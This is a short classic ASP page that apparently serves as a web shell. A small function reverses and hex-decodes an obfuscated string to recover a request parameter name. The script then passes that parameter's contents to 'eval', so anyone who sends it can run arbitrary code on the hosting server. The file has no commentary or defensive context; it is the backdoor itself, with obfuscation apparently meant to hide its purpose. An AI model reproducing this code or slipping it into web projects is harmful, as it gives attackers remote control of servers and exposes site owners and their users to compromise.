<%
function boy(text)
    const key="gw"

    dim str : str=text
    dim str1
    dim str2 : str2=strreverse(str)

    for i=1 to len(str2) step 4

        str1=str1 & ChrW(cint("&H" & mid(str2,i,4)))
    next
    boy=mid(str1,len(key)+1,len(str)-len(key))
end function

eval request(boy("2300D20077007600"))
%>